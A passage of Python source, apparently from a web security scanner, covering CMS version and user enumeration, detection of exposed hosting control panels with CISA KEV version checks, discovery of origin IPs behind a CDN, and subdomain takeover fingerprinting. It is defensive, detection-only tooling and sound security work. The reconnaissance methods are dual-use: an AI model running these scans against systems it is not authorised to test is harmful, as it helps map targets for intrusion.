                f"Deep checks cover {deep_list}.")
        else:
            result["note"] = ("No CMS identified. Weak signals: "
                              + (", ".join(f"{k}={v}" for k, v in det["candidates"].items())
                                 or "none")) if det["candidates"] else "No CMS identified."
        return result

    cms = det["cms"]
    findings = result["findings"]

    ver = _cms_version(domain, cms, home=home, base_sigs=base_sigs)
    result["version"] = ver["version"]
    result["version_source"] = ver["source"]
    if ver["version"]:
        findings.append({
            "name": f"{_cms_name(cms)} version disclosed",
            "severity": "low", "path": ver["source"],
            "detail": f"{_cms_name(cms)} {ver['version']} (from {ver['source']})",
            "confidence": "version-inference",
        })
        latest = _cms_latest(cms)
        result["latest_version"] = latest
        od = _outdated_finding(cms, ver["version"], latest)
        if od:
            findings.append(od)
        if cms == "joomla":
            _joomla_kev_checks(domain, ver["version"], findings)
        elif cms == "wordpress":
            _wp_two_shell_checks(ver["version"], findings)

    _name = _cms_name(cms)
    if result["platforms"]:
        if _name in result["platforms"]:
            result["corroborated_by"] = "platform fingerprint"
            result["signals"] = list(result["signals"]) + ["platform fingerprint agrees"]
        elif result["not_deep_scanned"]:
            result["platform_conflict"] = (
                f"detected {_name}, but fingerprinting also matched "
                f"{', '.join(result['not_deep_scanned'])}")

    brand = None
    try:
        brand = _site_brand(domain, home) if home is not None else None
    except Exception:
        pass

    result["paths_probed"] = _cms_probe_paths(domain, cms, base_sigs, brand, findings)

    if cms == "wordpress":
        _xmlrpc_check(domain, base_sigs, findings)
        result["paths_probed"] += 1
        enum = _cms_enumerate_wordpress(domain, findings, home=home)
        result["users"] = enum["users"]
        result["plugins"] = enum["plugins"]
        result["themes"] = enum["themes"]
        feed = _wordfence_feed()
        if feed is not None:
            comps = ([("plugin", p["name"], p["version"]) for p in enum["plugins"]]
                     + [("theme", t["name"], t["version"]) for t in enum["themes"]])
            findings.extend(_wp_component_vulns(comps, feed))
            result["vuln_feed"] = "Wordfence Intelligence v3"
        else:
            result["vuln_feed"] = None
    elif cms == "prestashop":
        _prestashop_robots_admin(domain, findings)
        result["paths_probed"] += 1
    elif cms == "drupal":
        result["users"] = _drupal_jsonapi_users(domain, findings)
        result["paths_probed"] += 1

    counts = {}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    result["severity_counts"] = counts
    result["total_findings"] = len(findings)
    result["cms_name"] = _cms_name(cms)
    return result


# ═══════════════════════════════════════════════════════════════
# MODULE: HOSTING CONTROL PANELS
# ═══════════════════════════════════════════════════════════════
# A control panel is not a CMS. A CMS runs the website; a control panel runs
# the server — mail accounts, databases, FTP users, DNS, backups. So finding
# one is a different kind of finding: it is an administrative interface for the
# whole hosting account, and the usual expectation is that it is restricted by
# IP or sits behind a VPN rather than being open to the internet.
#
# Panels mostly listen on their own ports, so detection probes those ports as
# well as a handful of paths on 80/443.
#
# Two things make this prone to false positives, and both are guarded below:
#
#   1. A hosting company's own website mentions cPanel and Plesk constantly.
#      Detection therefore matches a panel's login interface — its title, its
#      cookies, its specific markup — never the product name in page text.
#   2. Cloudflare accepts connections on 2052-2096, 8080, 8443 and 8880 for
#      every domain it fronts. An open 2083 on a Cloudflare-fronted site is the
#      edge, so a port alone is never a detection; but the edge forwards HTTP on
#      those ports to the origin, so a login page that comes back IS the
#      customer's panel and is still reported.

_PANEL_UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                           "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
             "Accept": "*/*"}

# name -> (ports, paths, signatures, severity)
# A signature is (where, regex, label). Matching the login interface, not the
# product name: "cPanel" in prose is marketing, "<title>cPanel Login</title>"
# is a login page.
_PANELS = {
    "cPanel": {
        "ports": [2082, 2083],
        "paths": ["/cpanel", "/cpanel/"],
        "sig": [("body", r'<title>\s*cPanel\s*(?:Login)?\s*</title>', "cPanel login title"),
                ("body", r'cpanel-?(?:login|logo)|/cpsess\d+/', "cPanel session markup"),
                ("header", r'set-cookie:[^\n]*cprelogin', "cPanel prelogin cookie")],
        "severity": "high",
    },
    "WHM": {
        "ports": [2086, 2087],
        "paths": ["/whm", "/whm-server-status"],
        "sig": [("body", r'<title>\s*WHM\s*(?:Login)?\s*</title>', "WHM login title"),
                ("body", r'whostmgr', "WHM markup")],
        "severity": "high",
    },
    "cPanel Webmail": {
        "ports": [2095, 2096],
        "paths": ["/webmail"],
        "sig": [("body", r'<title>\s*Webmail\s*</title>', "Webmail login title"),
                ("body", r'webmaild|roundcube.*cpanel', "cPanel webmail markup")],
        "severity": "medium",
    },
    "Plesk": {
        "ports": [8443, 8880],
        "paths": ["/login_up.php", "/login_up.php3"],
        # "Plesk Obsidian" appears in every hosting company's sales copy, so
        # the product string alone is not evidence; it has to accompany the
        # login form.
        "sig": [("body", r'(?is)Plesk\s+(?:Obsidian|Onyx).{0,2000}?(?:login_up\.php|name=["\']passwd["\']|id=["\']loginForm)',
                 "Plesk build beside a login form"),
                ("body", r'<title>[^<]*Plesk[^<]*</title>', "Plesk login title"),
                ("header", r'set-cookie:[^\n]*PLESKSESSID', "Plesk session cookie")],
        "severity": "high",
    },
    "DirectAdmin": {
        "ports": [2222],
        "paths": [],
        "sig": [("body", r'<title>\s*DirectAdmin\s*(?:Login)?\s*</title>', "DirectAdmin login title"),
                ("body", r'DirectAdmin\s+Web\s+Control\s+Panel', "DirectAdmin markup")],
        "severity": "high",
    },
    "Webmin": {
        "ports": [10000],
        "paths": ["/webmin/"],
        "sig": [("body", r'<title>\s*Login to Webmin\s*</title>', "Webmin login title"),
                ("body", r'webmin.*session_login\.cgi', "Webmin login form")],
        "severity": "high",
    },
    "Usermin": {
        "ports": [20000],
        "paths": [],
        "sig": [("body", r'<title>\s*Login to Usermin\s*</title>', "Usermin login title")],
        "severity": "medium",
    },
    "Virtualmin": {
        "ports": [10000],
        "paths": [],
        "sig": [("body", r'<title>\s*Login to Virtualmin\s*</title>', "Virtualmin login title")],
        "severity": "high",
    },
    "CyberPanel": {
        "ports": [8090],
        "paths": [],
        "sig": [("body", r'<title>[^<]*CyberPanel[^<]*</title>', "CyberPanel login title")],
        "severity": "high",
    },
    "aaPanel": {
        "ports": [8888, 7800],
        "paths": ["/bt", "/login"],
        "sig": [("body", r'aaPanel\s+Linux\s+panel|Login with aaPanel', "aaPanel login markup"),
                ("body", r'宝塔(?:面板|Linux面板)', "BT panel markup")],
        "severity": "high",
    },
    "Hestia": {
        "ports": [8083],
        "paths": ["/login/"],
        "sig": [("body", r'Hestia Control Panel|Welcome to Hestia', "Hestia login markup")],
        "severity": "high",
    },
    "VestaCP": {
        "ports": [8083],
        "paths": ["/login/"],
        "sig": [("body", r'Vesta Control Panel', "Vesta login markup")],
        "severity": "high",
    },
    "CentOS Web Panel": {
        "ports": [2030, 2031],
        "paths": [],
        "sig": [("body", r'CentOS\s*-?\s*WebPanel|CWP\s+Login', "CWP login markup")],
        "severity": "high",
    },
    "ISPConfig": {
        "ports": [8080],
        "paths": [],
        "sig": [("body", r'<title>\s*ISPConfig[^<]*</title>', "ISPConfig login title")],
        "severity": "high",
    },
    "Froxlor": {
        "ports": [],
        "paths": ["/", "/froxlor/"],
        "sig": [("body", r'<title>\s*Froxlor Server Management Panel\s*</title>', "Froxlor login title")],
        "severity": "high",
    },
    "Cockpit": {
        "ports": [9090],
        "paths": [],
        "sig": [("body", r'is_cockpit_client|cockpit/static/login', "Cockpit login markup"),
                ("body", r'<title>\s*Cockpit\s*</title>', "Cockpit title")],
        "severity": "high",
    },
    "Ajenti": {
        "ports": [8000],
        "paths": [],
        "sig": [("body", r'<title>\s*Ajenti\s*</title>|ajenti\.core', "Ajenti login markup")],
        "severity": "high",
    },
}

# Ports a CDN edge answers for every domain it fronts. On a CDN-fronted target
# an open TCP port here says nothing about the origin. Shared with the ports
# module so the two lists cannot drift apart again (this one used to miss 8080,
# ISPConfig's port, which Cloudflare proxies).
_CDN_PROXIED_PANEL_PORTS = set(_CLOUDFLARE_EDGE_PORTS) - {80, 443}

# Hostnames cPanel creates for every account. They are often left unproxied
# ("grey cloud") and point straight at the origin, so they reach the panel even
# when the main domain sits behind a CDN.
_CPANEL_SERVICE_HOSTS = ("cpanel", "webmail", "whm", "webdisk")

# Per-panel version patterns: (where, regex). "header" reads response headers.
_PANEL_VERSIONS = {
    "Plesk": [("body", r'Plesk\s+(?:Obsidian|Onyx)\s+v?([\d.]+)')],
    "cPanel": [("body", r'cPanel[^\d<]{0,12}(\d+\.\d+[\d.]*)')],
    "WHM": [("body", r'WHM[^\d<]{0,12}(\d+\.\d+[\d.]*)')],
    "DirectAdmin": [("body", r'DirectAdmin\s+v?(\d+\.\d+[\d.]*)')],
    "Webmin": [("header", r'MiniServ/([\d.]+)'), ("body", r'Webmin\s+v?(\d+\.\d+)')],
    "Usermin": [("header", r'MiniServ/([\d.]+)')],
    "Virtualmin": [("header", r'MiniServ/([\d.]+)')],
    "CyberPanel": [("body", r'CyberPanel\s+v?(\d+\.\d+[\d.]*)')],
    "ISPConfig": [("body", r'ISPConfig\s+v?(\d+\.\d+[\d.]*)')],
    "CentOS Web Panel": [("body", r'(?:CWP|Control Web Panel)[^\d<]{0,30}(0\.9\.8\.\d+)')],
}

# Known-exploited versions (CISA KEV). Detection only: the version read from the
# panel is compared with the fixed release.
_PANEL_KEV = {
    "Webmin": [("CVE-2019-15107", None, "1.920",
                "password_change.cgi command injection, fixed in 1.930")],
    "CentOS Web Panel": [("CVE-2022-44877", None, "0.9.8.1146",
                          "unauthenticated command injection in the login page, fixed in 0.9.8.1147")],
}


def _panel_http(domain, port, path="/", timeout=6, panel=None):
    """
    Fetch a path on a specific port.

    Both schemes are tried until one answers with the panel's signature. The
    old version kept the first answer it got, and Webmin in SSL mode answers
    plain HTTP with "This web server is running in SSL mode": a normal 200,
    so HTTPS was never tried and Webmin was never found.
    """
    if not HAS_REQUESTS:
        return None
    hostport = f"{domain}:{port}" if port else domain
    plain_first = port in (2082, 2086, 2095, 8880, 2052, 8080)
    schemes = ("http", "https") if plain_first else ("https", "http")
    first = None
    for scheme in schemes:
        try:
            r = requests.get(f"{scheme}://{hostport}{path}", headers=_PANEL_UA,
                             timeout=timeout, verify=False, allow_redirects=True)
        except Exception:
            continue
        if first is None:
            first = r
        if panel is None or _panel_match(r, panel):
            return r
    return first


def _panel_match(resp, panel):
    """Which of a panel's signatures this response satisfies."""
    if resp is None:
        return []
    try:
        body = resp.text or ""
    except Exception:
        body = ""
    headers = "\n".join(f"{k}: {v}" for k, v in resp.headers.items()).lower()
    hits = []
    for where, pattern, label in panel["sig"]:
        hay = headers if where == "header" else body
        if re.search(pattern, hay, re.I):
            hits.append(label)
    return hits


def _panel_version(resp, name=None):
    """Panel version, when the login page or its server header states one."""
    if resp is None:
        return None
    try:
        body = (resp.text or "")[:200_000]
    except Exception:
        body = ""
    headers = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    pats = _PANEL_VERSIONS.get(name) if name else [p for v in _PANEL_VERSIONS.values() for p in v]
    for where, pat in pats or []:
        m = re.search(pat, headers if where == "header" else body, re.I)
        if m:
            return m.group(1)
    return None


def _panel_kev(name, version):
    """KEV entries whose affected range contains this panel version."""
    out = []
    if not version:
        return out
    for cve, lo, hi, why in _PANEL_KEV.get(name, []):
        if lo and (_vcmp(version, lo) or 0) < 0:
            continue
        c = _vcmp(version, hi)
        if c is not None and c <= 0:
            out.append({"cve": cve, "why": why})
    return out


def scan_control_panels(domain):
    """
    Find hosting control panels exposed on the target.

    A control panel administers the whole server, so one reachable from the
    internet is worth reporting even when it is only a login page; it is
    medium by default (normal on shared hosting) and high when its version is
    known-exploited.

    Detection matches a panel's login interface, never the product name in page
    text. On a CDN-fronted target the proxied ports are still asked over HTTP,
    because the edge forwards them to the origin: a cPanel login coming back
    through it is the customer's cPanel. Only the bare "port is open" signal is
    ignored there, since the edge accepts those connections for every domain.
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    result = {"domain": domain, "panels": [], "ports_open": [], "ports_checked": 0,
              "cdn": None, "cdn_note": "", "findings": [], "notes": [],
              "service_hosts": []}

    ips = resolve(domain) or {}
    target_ip = (ips.get("v4") or [None])[0]
    if not target_ip:
        result["error"] = "cannot resolve domain"
        return result

    cdn = _cdn_identity(target_ip, domain)
    result["cdn"] = cdn

    all_ports = sorted({p for v in _PANELS.values() for p in v["ports"]})
    edge_ports = set()
    if cdn:
        edge_ports = _CDN_PROXIED_PANEL_PORTS if cdn == "cloudflare" else set()
        if edge_ports:
            result["cdn_note"] = (
                f"{domain} resolves to the {cdn} edge, which accepts connections on "
                f"{', '.join(str(p) for p in sorted(edge_ports & set(all_ports)))} for every "
                f"domain it fronts. Those ports are still asked over HTTP (the edge forwards "
                f"them to the origin), but an open port alone is not reported.")
            result["notes"].append(result["cdn_note"])
    result["ports_checked"] = len(all_ports)

    def _open(port):
        try:
            with socket.create_connection((target_ip, port), timeout=2.5):
                return port
        except Exception:
            return None

    # Reuse the port scan of this run when there is one: it already connected
    # to most panel ports, against the same address. Only the panel ports it
    # does not cover are connected to here.
    known_open, to_connect = set(), list(all_ports)
    ps = shared_get("ports", domain, timeout=_env_int("KUMO_PANEL_WAIT", 300, 0))
    if ps and not ps.get("error") and ps.get("target_ip") == target_ip:
        scanned = {r.get("port") for r in ps.get("results", []) if isinstance(r, dict)}
        known_open = {p.get("port") for p in ps.get("open", []) if isinstance(p, dict)} & set(all_ports)
        to_connect = [p for p in all_ports if p not in scanned]
        result["ports_reused"] = len(all_ports) - len(to_connect)
        result["notes"].append(
            f"Reused the port scan for {result['ports_reused']} of {len(all_ports)} panel ports; "
            f"connected to the other {len(to_connect)} here.")
    opened = set()
    if to_connect:
        with concurrent.futures.ThreadPoolExecutor(max_workers=min(16, len(to_connect))) as ex:
            opened = {p for p in ex.map(_open, to_connect) if p}
    result["ports_open"] = sorted(known_open | opened)
    result["ports_connected"] = len(to_connect)

    base_sigs = _catchall_baseline(domain)

    jobs = []
    for name, panel in _PANELS.items():
        for port in panel["ports"]:
            if port in result["ports_open"]:
                jobs.append((name, domain, port, "/"))
        for path in panel["paths"]:
            jobs.append((name, domain, None, path))

    # cPanel's own service hostnames
    for sub in _CPANEL_SERVICE_HOSTS:
        host = f"{sub}.{domain}"
        sips = _host_ips(host)
        if not sips:
            continue
        behind = bool(_cdn_identity(sips[0]))
        result["service_hosts"].append({"host": host, "ip": sips[0], "behind_cdn": behind,
                                        "origin_exposed": bool(cdn) and not behind})
        for name in ("cPanel", "WHM", "cPanel Webmail"):
            jobs.append((name, host, None, "/"))

    def probe(job):
        name, host, port, path = job
        panel = _PANELS[name]
        if port:
            r = _panel_http(host, port, "/", panel=panel)
        else:
            r = _cms_get(host, path, timeout=6)
            if r is not None and path != "/" and host == domain:
                if _is_catchall(r, base_sigs, path) or _looks_soft_404(r):
                    return None
        hits = _panel_match(r, panel)
        if not hits:
            return None
        try:
            size = len(r.content or b"")
        except Exception:
            size = None
        ver = _panel_version(r, name)
        return {"panel": name, "host": host, "port": port,
                "path": path if not port else "/",
                "url": getattr(r, "url", ""), "status": r.status_code, "size": size,
                "signals": hits, "version": ver, "kev": _panel_kev(name, ver)}

    found = []
    if jobs:
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            found = [x for x in ex.map(probe, jobs) if x]

    # One panel per (host, port): Webmin and Virtualmin share 10000, Hestia and
    # Vesta share 8083. The answer with the most signals wins; a tie goes to the
    # more specific product (the one whose own title matched).
    best = {}
    for f in found:
        k = (f["host"], f["port"] or f["path"])
        cur = best.get(k)
        if not cur or len(f["signals"]) > len(cur["signals"]) or (
                len(f["signals"]) == len(cur["signals"]) and f["panel"] in ("Virtualmin", "Hestia")):
            best[k] = f
    # then one entry per panel product, strongest evidence kept
    per_panel = {}
    for f in best.values():
        cur = per_panel.get(f["panel"])
        if not cur or len(f["signals"]) > len(cur["signals"]):
            per_panel[f["panel"]] = f

    result["panels"] = sorted(per_panel.values(), key=lambda x: x["panel"])
    for p in result["panels"]:
        where = (f"port {p['port']}" if p["port"] else
                 (f"{p['host']}" if p["host"] != domain else f"path {p['path']}"))
        sev = "high" if p["kev"] else "medium"
        p["severity"] = sev
        detail = (f"{p['panel']}" + (f" {p['version']}" if p["version"] else "")
                  + f" reachable on {where}. A control panel administers the whole hosting "
                    f"account; restrict it by IP or put it behind a VPN.")
        for k in p["kev"]:
            detail += f" Version is affected by {k['cve']} ({k['why']}; CISA KEV)."
        f = {
            "name": f"{p['panel']} control panel exposed",
            "severity": sev, "detail": detail,
            "url": p["url"], "port": p["port"], "path": p["path"], "host": p["host"],
            "status": p.get("status"), "size": p.get("size"),
            "evidence": ", ".join(p["signals"]),
            "confidence": "confirmed",
        }
        if p["kev"]:
            f["cve"] = p["kev"][0]["cve"]
        result["findings"].append(f)

    for sh in result["service_hosts"]:
        if sh["origin_exposed"]:
            result["findings"].append({
                "name": f"{sh['host']} bypasses the CDN",
                "severity": "low", "url": f"https://{sh['host']}/",
                "detail": (f"{domain} is behind {cdn}, but {sh['host']} resolves to {sh['ip']}, "
                           f"outside the CDN. That address is likely the origin server."),
                "confidence": "confirmed",
            })

    matched_ports = {p["port"] for p in result["panels"] if p["port"]}
    unexplained = [p for p in result["ports_open"]
                   if p not in matched_ports and p not in edge_ports]
    if unexplained:
        result["notes"].append(
            "Open on a known panel port with no panel interface recognised: "
            + ", ".join(str(p) for p in unexplained)
            + ". Something is listening; nothing identifies it as a control panel.")
    result["unexplained_ports"] = unexplained

    counts = {}
    for f in result["findings"]:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    result["severity_counts"] = counts
    result["total_found"] = len(result["panels"])
    return result


# ═══════════════════════════════════════════════════════════════
# MODULE: ORIGIN IP FINDER
# ═══════════════════════════════════════════════════════════════
# A CDN or WAF in front of a site only protects it while nobody can reach the
# origin directly. This module gathers candidate addresses from records the
# owner published themselves (MX, SPF, subdomains outside the CDN, common
# origin hostnames) and confirms a candidate by asking it for the site with
# the right Host header and comparing the answer to the real homepage.

_ORIGIN_HOSTS = ("origin", "direct", "direct-connect", "origin-www", "www-origin", "backend",
                 "cpanel", "webmail", "mail", "ftp", "dev", "staging", "old", "server", "host")


def _is_public_ipv4(ip):
    try:
        a = ipaddress.ip_address(ip)
        return a.version == 4 and not (a.is_private or a.is_loopback or a.is_reserved
                                       or a.is_link_local or a.is_multicast)
    except Exception:
        return False


def _origin_candidates(domain):
    """{ip: [where it came from, ...]} for addresses outside the CDN."""
    cands = {}

    def add(ip, why):
        if _is_public_ipv4(ip) and not _cdn_identity(ip):
            cands.setdefault(ip, [])
            if why not in cands[ip]:
                cands[ip].append(why)

    # MX hosts: mail is very often on the same box as the site
    for a in dns_query(domain, "MX") or []:
        host = (a.get("data") or "").split()[-1].rstrip(".")
        for ip in _host_ips(host):
            add(ip, f"MX {host}")

    # SPF: ip4 ranges (single addresses only) and a/mx mechanisms
    for txt in _txt_values(dns_query(domain, "TXT") or []):
        if not txt.lower().startswith("v=spf1"):
            continue
        for tok in txt.split():
            t = tok.lower().lstrip("+")
            if t.startswith("ip4:"):
                val = t[4:]
                if "/" not in val or val.endswith("/32"):
                    add(val.split("/")[0], "SPF ip4")
            elif t == "a" or t.startswith("a:"):
                h = t[2:] if t.startswith("a:") else domain
                for ip in _host_ips(h):
                    add(ip, f"SPF a ({h})")

    # common origin / service hostnames
    def look(sub):
        host = f"{sub}.{domain}"
        return host, _host_ips(host)
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
        for host, ips in ex.map(look, _ORIGIN_HOSTS):
            for ip in ips:
                add(ip, host)

    # subdomains already enumerated in this scan (shared, not re-queried)
    try:
        inv = _ONCE.get(("subdomains", domain.lower()))
        rows = (inv["val"] or {}).get("resolved", []) if inv and inv["ev"].is_set() else []
        for row in rows:
            for ip in row.get("ips") or ([row["ip"]] if row.get("ip") not in (None, "-") else []):
                add(ip, row["subdomain"])
    except Exception:
        pass
    return cands


def _origin_verify(ip, domain, ref_title, ref_body):
    """Does this IP serve the site? Returns (verdict, detail)."""
    for scheme in ("https", "http"):
        try:
            r = requests.get(f"{scheme}://{ip}/", headers={"Host": domain, "User-Agent": DEFAULT_UA},
                             timeout=6, verify=False, allow_redirects=False)
        except Exception:
            continue
        h = {k.lower(): str(v).lower() for k, v in r.headers.items()}
        if ("cf-ray" in h or h.get("server") == "cloudflare" or "x-amz-cf-id" in h
                or "x-sucuri-id" in h or "akamai" in h.get("server", "")
                or "x-akamai-transformed" in h or "fastly" in h.get("x-served-by", "")
                or "cloudfront" in h.get("via", "")):
            return "edge", "answers through a CDN edge, not the origin"
        loc = r.headers.get("Location", "")
        if r.status_code in (301, 302, 307, 308) and domain in loc:
            return "likely", f"{scheme.upper()} redirects to {loc[:80]} for Host {domain}"
        t = _page_title(r)
        body = (r.text or "")[:3000]
        if ref_title and t and t.strip().lower() == ref_title.strip().lower():
            return "confirmed", f"{scheme.upper()} answers Host {domain} with the same page title \"{t[:60]}\""
        if ref_body and body and _similar(body, ref_body) >= 0.85:
            return "confirmed", f"{scheme.upper()} answers Host {domain} with the same homepage"
        return "no", f"{scheme.upper()} {r.status_code}, different content"
    return "no", "no HTTP answer"


def scan_origin(domain):
    """Find the origin server behind a CDN or WAF."""
    if not HAS_REQUESTS:
        return {"error": "requests required"}
    ips = resolve(domain) or {}
    front = (ips.get("v4") or [None])[0]
    if not front:
        return {"error": "cannot resolve domain"}
    cdn = _cdn_identity(front, domain)
    result = {"domain": domain, "front_ip": front, "cdn": cdn, "candidates": [],
              "origins": [], "findings": []}
    if not cdn:
        result["note"] = f"{domain} does not resolve to a known CDN edge; {front} is likely the origin itself."
        return result

    ref_title, ref_body = "", ""
    try:
        h = requests.get(f"https://{domain}/", timeout=8, verify=False,
                         headers={"User-Agent": DEFAULT_UA})
        ref_title, ref_body = _page_title(h), (h.text or "")[:3000]
    except Exception:
        pass

    cands = _origin_candidates(domain)
    order = sorted(cands, key=lambda ip: -len(cands[ip]))[:25]

    def chk(ip):
        v, d = _origin_verify(ip, domain, ref_title, ref_body)
        return {"ip": ip, "sources": cands[ip], "verdict": v, "detail": d}
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        result["candidates"] = list(ex.map(chk, order))
    result["origins"] = [c for c in result["candidates"] if c["verdict"] in ("confirmed", "likely")]
    for c in result["origins"]:
        result["findings"].append({
            "name": f"Origin server reachable directly: {c['ip']}",
            "severity": "medium" if c["verdict"] == "confirmed" else "low",
            "url": f"https://{c['ip']}/",
            "detail": (f"{domain} sits behind {cdn}, but {c['ip']} ({', '.join(c['sources'][:3])}) "
                       f"serves it too: {c['detail']}. Traffic sent there skips the CDN and its WAF. "
                       f"Allow only the CDN's addresses at the origin firewall."),
            "confidence": "confirmed" if c["verdict"] == "confirmed" else "needs-review",
        })
    result["severity_counts"] = {}
    for f in result["findings"]:
        result["severity_counts"][f["severity"]] = result["severity_counts"].get(f["severity"], 0) + 1
    result["total_found"] = len(result["origins"])
    return result


# ═══════════════════════════════════════════════════════════════
# MODULE: SUBDOMAIN TAKEOVER
# ═══════════════════════════════════════════════════════════════
# A subdomain whose CNAME still points at a third-party service after the
# account or resource behind it was deleted can be claimed by anyone who
# registers that resource. Fingerprints come from the community list
# can-i-take-over-xyz (data/takeover_fingerprints.json, refresh with
# `kumo.py --update-takeover`). Kumo adds a CNAME map for the services that
# list no CNAME, because a body fingerprint alone ("404 Not Found") would match
# half the web.
#
# Verdicts, strongest first:
#   vulnerable   service marked Vulnerable, CNAME matches, and its unclaimed
#                fingerprint (or NXDOMAIN, for NXDOMAIN-type services) is seen
#   unregistered the CNAME target's registrable domain does not exist at all:
#                anyone can buy it and serve content on the subdomain
#   dangling     CNAME points somewhere that returns NXDOMAIN, service unknown
#   edge case    service marked Edge case and its fingerprint is seen: depends
#                on account settings, needs a manual check
#
# Detection only: nothing is ever registered or claimed.

_TAKEOVER_EXTRA_CNAMES = {
    "Github": ["github.io", "github.map.fastly.net"],
    "Heroku": ["herokuapp.com", "herokudns.com", "herokussl.com"],
    "Shopify": ["myshopify.com", "shops.myshopify.com"],
    "Netlify": ["netlify.app", "netlify.com"],
    "Tumblr": ["domains.tumblr.com"],
    "Webflow": ["proxy.webflow.com", "proxy-ssl.webflow.com"],
    "Wix": ["wixdns.net"],
    "Pantheon": ["pantheonsite.io"],
    "Readthedocs": ["readthedocs.io"],
    "Canny": ["canny.io"],
    "Cargo Collective": ["cargocollective.com"],
    "Intercom": ["custom.intercom.help"],
    "Tilda": ["tilda.ws"],
    "Pingdom": ["stats.pingdom.com"],
    "Campaign Monitor": ["createsend.com"],
    "Getresponse": ["gr8.com"],
    "Frontify": ["frontify.com"],
    "Landingi": ["landingi.com"],
    "Vercel": ["vercel-dns.com", "vercel.app"],
    "Smugsmug": ["domains.smugmug.com"],
    "Short.io": ["short.io"],
    "Smartling": ["smartling.com"],
    "Mashery": ["mashery.com"],
}

_TAKEOVER_DB = None


def _takeover_db():
    """Fingerprint list, loaded once: can-i-take-over-xyz + Kumo's CNAME map."""
    global _TAKEOVER_DB
    if _TAKEOVER_DB is not None:
        return _TAKEOVER_DB
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data",
                        "takeover_fingerprints.json")
    try:
        with open(path, encoding="utf-8") as fh:
            raw = json.load(fh)
    except Exception:
        raw = []
    db = []
    for e in raw:
        status = (e.get("status") or "").lower()
        if status == "not vulnerable":
            continue
        cnames = [c.lower().strip(".") for c in (e.get("cname") or [])
                  if c and not re.match(r'^\d+\.\d+\.\d+\.\d+$', c) and "://" not in c]
        cnames += _TAKEOVER_EXTRA_CNAMES.get(e.get("service"), [])
        if not cnames:
            continue            # no CNAME to anchor on: a body string alone is too weak
        db.append({
            "service": e.get("service"),
            "status": "vulnerable" if e.get("vulnerable") else "edge case",
            "cnames": sorted(set(cnames)),
            "fingerprint": e.get("fingerprint") or "",
            "nxdomain": bool(e.get("nxdomain")),
            "discussion": e.get("discussion") or "",
        })
    _TAKEOVER_DB = db
    return db


def _takeover_service(cname):
    """The service entry whose CNAME suffix matches, or None."""
    c = (cname or "").lower().strip(".")
    for e in _takeover_db():
        for suf in e["cnames"]:
            if c == suf or c.endswith("." + suf):
                return e
    return None


def _takeover_fetch(host):
    """Fetch a subdomain's root over https then http (overridable in tests)."""
    if not HAS_REQUESTS:
        return None
    for scheme in ("https", "http"):
        try:
            return requests.get(f"{scheme}://{host}/", timeout=8, verify=False,
                                allow_redirects=True,
                                headers={"User-Agent": DEFAULT_UA, "Accept": "*/*"})
        except Exception:
            continue
    return None


def _fingerprint_seen(resp, fp):
    """Does a response show the service's unclaimed fingerprint?"""
    if resp is None or not fp:
        return False
    m = re.match(r'^HTTP_STATUS=(\d{3})$', fp.strip())
    if m:
        return resp.status_code == int(m.group(1))
    body = ""
    try:
        body = resp.text or ""
    except Exception:
        pass
    # the list writes a few as regex ("Tunnel .*.ngrok.io not found"), some
    # with markdown backticks between alternative strings
    for part in [p.strip() for p in fp.split("` `")]:
        part = part.strip("`")
        if not part:
            continue
        try:
            if re.search(part, body, re.I):
                return True
        except re.error:
            if part.lower() in body.lower():
                return True
    return False


def _registrable_missing(host):
    """True if the registrable domain of host does not exist (NXDOMAIN on SOA)."""
    reg = _registrable(host)
    if not reg or "." not in reg:
        return False
    _, st = dns_query_ex(reg, "SOA")
    return st == "nxdomain"


def _takeover_check(name):
    """Assess one name. Returns a finding dict or None."""
    ch = _dns_chain(name)
    if not ch["cnames"]:
        return None
    target = ch["cnames"][-1]
    svc = _takeover_service(target) or next(
        (_takeover_service(c) for c in ch["cnames"] if _takeover_service(c)), None)

    base = {"subdomain": name, "cname": target, "cname_chain": ch["cnames"],
            "dns_status": ch["status"]}

    if svc:
        if svc["nxdomain"]:
            if ch["status"] == "nxdomain":
                return {**base, "service": svc["service"], "verdict": svc["status"],
                        "severity": "high" if svc["status"] == "vulnerable" else "medium",
                        "evidence": f"CNAME to {target} ({svc['service']}) returns NXDOMAIN"}
            return None
        if ch["status"] == "nxdomain":
            # the service hostname itself is gone: the resource was deleted
            return {**base, "service": svc["service"], "verdict": svc["status"],
                    "severity": "high" if svc["status"] == "vulnerable" else "medium",
                    "evidence": f"CNAME to {target} ({svc['service']}) no longer resolves"}
        resp = _takeover_fetch(name)
        if _fingerprint_seen(resp, svc["fingerprint"]):
            return {**base, "service": svc["service"], "verdict": svc["status"],
                    "severity": "high" if svc["status"] == "vulnerable" else "low",
                    "http_status": getattr(resp, "status_code", None),
                    "evidence": f"{svc['service']} unclaimed-resource page: "
                                f"\"{svc['fingerprint'][:80]}\""}
        return None

    if ch["status"] == "nxdomain":
        if _registrable_missing(target):
            return {**base, "service": None, "verdict": "unregistered", "severity": "high",
                    "evidence": f"CNAME target domain {_registrable(target)} is not registered"}
        return {**base, "service": None, "verdict": "dangling", "severity": "medium",
                "evidence": f"CNAME to {target} returns NXDOMAIN"}
    return None


def _ns_takeover(domain):
    """Nameservers of the domain whose own registrable domain does not exist."""
    out = []
    ans, st = dns_query_ex(domain, "NS")
    if st != "ok":
        return out
    seen = set()
    for a in ans or []:
        if a.get("type") != 2:
            continue
        ns = (a.get("data") or "").rstrip(".").lower()
        reg = _registrable(ns)
        if not ns or reg in seen:
            continue
        seen.add(reg)
        if _registrable_missing(ns):
            out.append({"subdomain": domain, "cname": ns, "cname_chain": [ns],
                        "service": None, "verdict": "unregistered", "severity": "critical",
                        "evidence": f"nameserver {ns} sits on {reg}, which is not registered: "
                                    f"whoever buys it controls the zone"})
    return out


def scan_takeover(domain):
    """Subdomain takeover: dangling CNAMEs, unclaimed services, unregistered NS domains."""
    inv = scan_subdomains(domain) or {}
